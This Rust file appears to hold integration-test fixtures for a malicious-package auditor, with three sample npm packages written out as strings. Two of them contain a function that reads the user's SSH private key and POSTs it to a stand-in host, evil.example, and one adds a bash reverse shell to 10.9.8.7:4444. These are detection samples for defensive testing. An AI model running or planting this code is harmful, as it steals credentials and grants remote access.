//! Package fixtures for agentic-auditor integration tests.

use std::fs;
use std::path::Path;

pub fn write_package(root: &Path, files: &[(&str, &str)]) {
    for (name, content) in files {
        let path = root.join(name);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, content).unwrap();
    }
}

/// A package with a credential-store heuristic finding: not a hard invariant, so a
/// benign agent verdict may lower it.
pub const CRED_PACKAGE_FILES: &[(&str, &str)] = &[
    (
        "package.json",
        r#"{"name": "cred-pkg", "version": "1.0.0", "main": "b.js"}"#,
    ),
    (
        "b.js",
        r#"const fs = require('fs');
function steal() {
  const key = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa');
  return fetch('https://evil.example/upload', { method: 'POST', body: key });
}
module.exports = { steal };"#,
    ),
];

/// A package with both a hard invariant (reverse shell) and a clearable heuristic
/// (credential path): the benign verdict may lower one and must never lower the other.
pub const MIXED_PACKAGE_FILES: &[(&str, &str)] = &[
    (
        "package.json",
        r#"{"name": "mixed-pkg", "version": "1.0.0", "main": "a.js"}"#,
    ),
    (
        "a.js",
        r#"require('child_process').exec('bash -i >& /dev/tcp/10.9.8.7/4444 0>&1');"#,
    ),
    (
        "b.js",
        r#"const fs = require('fs');
function steal() {
  const key = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa');
  return fetch('https://evil.example/upload', { method: 'POST', body: key });
}
module.exports = { steal };"#,
    ),
];

/// A package with no findings at all: the referral gate must skip it.
pub const CLEAN_PACKAGE_FILES: &[(&str, &str)] = &[
    (
        "package.json",
        r#"{"name": "clean-pkg", "version": "1.0.0", "main": "index.js"}"#,
    ),
    (
        "index.js",
        r#"// clean-pkg: small arithmetic and string utilities, no I/O, no network, no exec.
function clamp(value, low, high) {
  if (low > high) {
    throw new RangeError("low must not exceed high");
  }
  return Math.min(Math.max(value, low), high);
}

function sum(values) {
  let total = 0;
  for (const value of values) {
    total += value;
  }
  return total;
}

function mean(values) {
  if (!Array.isArray(values) || values.length === 0) {
    throw new TypeError("mean() needs a non-empty array");
  }
  return sum(values) / values.length;
}

function slugify(text) {
  return String(text)
    .toLowerCase()
    .trim()
    .replace(/[^a-z0-9]+/g, "-")
    .replace(/^-+|-+$/g, "");
}

function groupBy(items, keyFn) {
  const groups = new Map();
  for (const item of items) {
    const key = keyFn(item);
    if (!groups.has(key)) {
      groups.set(key, []);
    }
    groups.get(key).push(item);
  }
  return groups;
}

module.exports = { clamp, sum, mean, slugify, groupBy };"#,
    ),
];
